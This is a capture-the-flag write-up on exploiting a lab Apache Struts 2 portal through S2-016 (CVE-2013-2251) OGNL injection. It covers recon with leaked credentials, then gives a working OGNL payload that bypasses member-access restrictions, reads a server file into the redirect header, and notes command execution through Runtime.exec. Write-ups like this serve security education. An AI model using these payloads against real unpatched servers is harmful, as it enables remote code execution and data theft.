# Naval Struts — CTF Writeup

**Target:** `http://3.1.224.56:10090/` — Apache Struts 2 portal ("National
Declassified Archives", `.action` URLs + `JSESSIONID`)
**Flag:** `AJCCBC{struts2_s2_016_d3cl4ss1f13d_0gnl_rce_v4ult_X6zk4CUjS9c2kt2q}`

## Recon

- `.action` endpoints (`index.action`, `archive/search.action`,
  `archive/export.action`) and a `JSESSIONID` cookie → Apache Struts 2.
- `/api/v1/catalog-status.json` leaks `"version":"2.4.1-rc1"` and a
  `sealed_index` endpoint.
- `/portal/officer/` returns 401 with an HTML comment leaking interim creds:
  `duty_officer_temp / InterimAcc3ss!2026`. Login succeeds but grants
  "PENDING APPROVAL" (0 records) — a rabbit hole.
- `/api/v1/records/sealed` requires `X-Clearance-Level`; every tier returns the
  same base64 `[REDACTED]` memorandum — decoy.

## The vuln — S2-016 / CVE-2013-2251 (OGNL injection)

`DefaultActionMapper` evaluates `redirect:` / `redirectAction:` parameter
prefixes as OGNL inside `ActionContext` (Struts 2.0.0–2.3.15).

Proof:

```
GET /index.action?redirect:${3*7}        →  Location: /21
GET /index.action?redirectAction:${3*7}  →  Location: /21.action
```

## Exploitation

- Static calls are blocked until member access is reset:
  `(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).`
- `Runtime.exec(String)` tokenizes on whitespace (no shell quoting);
  `ProcessBuilder` constructor calls are blocked.
- **Exfil channel:** the OGNL result becomes the `Location` header of the 302.
  Reading a file with `FileReader` + `Scanner` dumps contents into the header:

```
redirect:${(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).
  (#f=new java.io.FileReader('/app/flag.txt')).
  (#s=new java.util.Scanner(#f)).(#s.useDelimiter('\\A')).
  (#s.hasNext()).(#s.next())}
```

- For command output, `Scanner` + `useDelimiter('\\A')` + `hasNext()` guard on
  `Runtime.exec('...').getInputStream()` works (`uid=1001(tomcat)`).

## Loot

`/app/flag.txt` (and `.flag.txt.bak`) contain the security debrief naming the
vuln — CVE-2013-2251 S2-016 — plus the official flag. Also found
`legacy_tomcat_users.xml.bak` (`tomcat_ops / N4v4lArch!v3_legacy`) and
`fleet_records_2012.zip` (password `RTN-2012` per README) — unused.
